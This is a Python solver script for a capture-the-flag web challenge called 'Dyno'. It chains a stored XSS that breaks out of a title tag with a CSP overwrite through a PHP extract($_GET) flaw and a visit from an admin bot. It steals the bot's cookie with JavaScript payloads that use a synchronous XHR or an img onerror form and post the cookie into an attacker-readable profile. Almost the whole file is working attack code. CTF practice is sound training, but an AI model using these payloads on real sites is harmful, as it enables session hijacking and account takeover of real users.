#!/usr/bin/env python3
import argparse
import html
import re
import secrets
import sys
import time
from urllib.parse import urlencode

import requests
from urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

FLAG_RE = re.compile(r"(?:MetaCTF|CTF|flag)\{[^}\r\n<]+\}", re.I)


def norm_base(url: str) -> str:
    return url.rstrip("/")


def js_string(s: str) -> str:
    # Safe enough for embedding generated ids inside single-quoted JS strings.
    return s.replace("\\", "\\\\").replace("'", "\\'")


def make_sync_xhr_payload(leak_id: str) -> str:
    # The previous form-submit payload can lose a race because the bot quits
    # right after Selenium client.get(url) returns. Synchronous XHR executes
    # while parsing the injected <script>, so it blocks page load until the
    # same-origin POST has finished.
    lid = js_string(leak_id)
    js = f"""
</title><script>
(function(){{
  var c = document.cookie || 'NO_COOKIE';
  var body = 'id=' + encodeURIComponent('{lid}') +
             '&name=' + encodeURIComponent(c) +
             '&email=' + encodeURIComponent('x@y.zz') +
             '&bio=' + encodeURIComponent(c);
  var x = new XMLHttpRequest();
  x.open('POST', '/create_profile.php', false);
  x.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
  try {{ x.send(body); }} catch(e) {{}}
}})();
</script>
"""
    return "".join(line.strip() for line in js.splitlines())


def make_img_onerror_payload(leak_id: str) -> str:
    # Slower fallback; useful if sync XHR is disabled in a variant browser.
    lid = js_string(leak_id)
    js = (
        "var c=document.cookie||'NO_COOKIE';"
        "var f=document.createElement('form');f.method='POST';f.action='/create_profile.php';"
        f"var d={{id:'{lid}',name:c,email:'x@y.zz',bio:c}};"
        "for(var k in d){var i=document.createElement('input');i.name=k;i.value=d[k];f.appendChild(i)}"
        "document.documentElement.appendChild(f);f.submit();"
    )
    # This executes from title context by closing title and using an error event.
    return "</title><img src=x onerror=\"" + html.escape(js, quote=True) + "\">"


def create_profile(session: requests.Session, web: str, profile_id: str, name: str, verify: bool):
    r = session.post(
        f"{web}/create_profile.php",
        data={
            "id": profile_id,
            "name": name,
            "email": "attacker@example.com",
            "bio": "attack profile",
        },
        allow_redirects=False,
        verify=verify,
        timeout=20,
    )
    if r.status_code not in (302, 303):
        print(f"[!] create_profile unexpected status: {r.status_code}")
        print(r.text[:1000])
        r.raise_for_status()


def build_review_url(web: str, attack_id: str) -> str:
    # Overwrite $CSP via extract($_GET) in profile.php.
    # Need inline script + same-origin XHR POST.
    csp = "; ".join([
        "default-src 'self'",
        "script-src 'self' 'unsafe-inline'",
        "connect-src 'self'",
        "style-src 'self' 'unsafe-inline'",
        "img-src 'self' data:",
        "font-src 'self'",
        "form-action 'self'",
        "base-uri 'self'",
    ])
    return f"{web}/profile.php?" + urlencode({"id": attack_id, "CSP": csp})


def submit_to_bot(session: requests.Session, bot: str, review_url: str, verify: bool):
    r = session.post(f"{bot}/visit", data={"url": review_url}, verify=verify, timeout=45)
    print(f"[*] bot status: {r.status_code}")
    print(r.text[:500])
    return r


def fetch_profile(session: requests.Session, web: str, profile_id: str, verify: bool):
    return session.get(f"{web}/profile.php?id={profile_id}", verify=verify, timeout=15)


def extract_flag_or_cookie(text: str):
    m = FLAG_RE.search(text)
    if m:
        return m.group(0)
    low = text.lower()
    if "flag=" in low or "metactf" in low or "ctf{" in low:
        return text[:2500]
    return None


def poll_leak(session: requests.Session, web: str, leak_id: str, verify: bool, tries: int, delay: float):
    leak_url = f"{web}/profile.php?id={leak_id}"
    print(f"[*] polling leak profile: {leak_url}")
    last = ""
    for i in range(1, tries + 1):
        try:
            r = fetch_profile(session, web, leak_id, verify)
            last = r.text
            print(f"    try {i:02d}: HTTP {r.status_code}, {len(r.text)} bytes")
            hit = extract_flag_or_cookie(r.text)
            if hit:
                return hit
        except Exception as e:
            last = repr(e)
            print(f"    try {i:02d}: {e}")
        time.sleep(delay)
    print("[-] no flag/leak found. last response snippet:")
    print(str(last)[:1200])
    return None


def run_variant(session, web, bot, verify, variant_name, payload_func, tries, delay, show=False):
    attack_id = "atk_" + secrets.token_hex(8)
    leak_id = "leak_" + secrets.token_hex(8)
    payload = payload_func(leak_id)
    review_url = build_review_url(web, attack_id)

    print(f"\n=== Variant: {variant_name} ===")
    print(f"[*] attack_id = {attack_id}")
    print(f"[*] leak_id   = {leak_id}")
    if show:
        print("[payload]")
        print(payload)
        print("[review_url]")
        print(review_url)

    create_profile(session, web, attack_id, payload, verify)
    print(f"[+] attack profile: {web}/profile.php?id={attack_id}")
    print(f"[+] review URL: {review_url}")

    submit_to_bot(session, bot, review_url, verify)
    leak = poll_leak(session, web, leak_id, verify, tries, delay)
    if leak:
        print("[+] Leak result:")
        print(leak)
        return True
    return False


def main():
    ap = argparse.ArgumentParser(description="Dyno CTF solver: stored XSS + CSP overwrite + sync XHR cookie leak")
    ap.add_argument("--web", required=True, help="web base URL, e.g. https://xxxx.live.sbhost.io")
    ap.add_argument("--bot", required=True, help="bot base URL, e.g. https://yyyy.live.sbhost.io")
    ap.add_argument("--insecure", action="store_true", help="disable TLS certificate verification")
    ap.add_argument("--tries", type=int, default=12, help="poll attempts per variant")
    ap.add_argument("--delay", type=float, default=1.0, help="delay between polls")
    ap.add_argument("--show", action="store_true", help="print payloads")
    args = ap.parse_args()

    web = norm_base(args.web)
    bot = norm_base(args.bot)
    verify = not args.insecure
    s = requests.Session()

    print(f"[*] web = {web}")
    print(f"[*] bot = {bot}")

    variants = [
        ("sync-xhr", make_sync_xhr_payload),
        ("img-onerror-form-fallback", make_img_onerror_payload),
    ]
    for name, func in variants:
        ok = run_variant(s, web, bot, verify, name, func, args.tries, args.delay, args.show)
        if ok:
            return 0

    print("[-] Failed. Re-run with --show and manually open the review URL locally to inspect HTML/CSP.")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
